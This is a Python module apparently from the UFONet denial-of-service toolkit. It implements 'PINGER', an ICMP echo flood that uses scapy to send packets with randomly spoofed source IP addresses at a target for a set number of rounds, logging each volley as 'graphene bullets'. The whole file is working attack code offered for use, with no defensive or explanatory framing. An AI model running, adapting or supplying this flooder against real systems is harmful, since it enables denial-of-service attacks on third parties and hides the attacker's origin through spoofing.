#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip
from core._target import target_host_port
import sys, random, socket
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

# UFONet ICMP (echo ping) attack (PINGER)
def randIP():
    ip = ".".join(map(str, (random.randint(0,255)for _ in range(4))))
    return ip

def randInt():
    x = random.randint(1,65535) # TCP ports
    return x

def pingerize(ip, sport, rounds, cfg=None):
    cfg = cfg if cfg is not None else AttackConfig()
    n=0
    try:
        for x in range (0,int(rounds)):
            n=n+1
            IP_p = IP()
            IP_p.src = randIP()
            try:
                IP_p.dst = ip
            except Exception:
                print("[Error] [AI] [PINGER] Imposible to resolve IP from 'target' -> [Aborting!]\n")
                break
            try:
                send(IP_p/ICMP(), verbose=0)
                print("[Info] [AI] [PINGER] Firing 'graphene bullets' ["+str(n)+"] -> [SHOOTING!]")
                cfg.pace(default=1.0)
            except Exception:
                print("[Error] [AI] [PINGER] Failed to engage with 'graphene bullets' ["+str(n)+"]")
    except Exception:
        print("[Error] [AI] [PINGER] Failing to engage... -> Is still target online? -> [Checking!]")

class PINGER(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] ICMP (PINGER) is ready to fire: [" , rounds, "graphene bullets ]")
        target, sport = target_host_port(target)
        try:
            ip = resolve_target_ip(target, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [PINGER] " + str(_gate))
            return
        pingerize(ip, sport, rounds, cfg) # attack with PINGER using threading
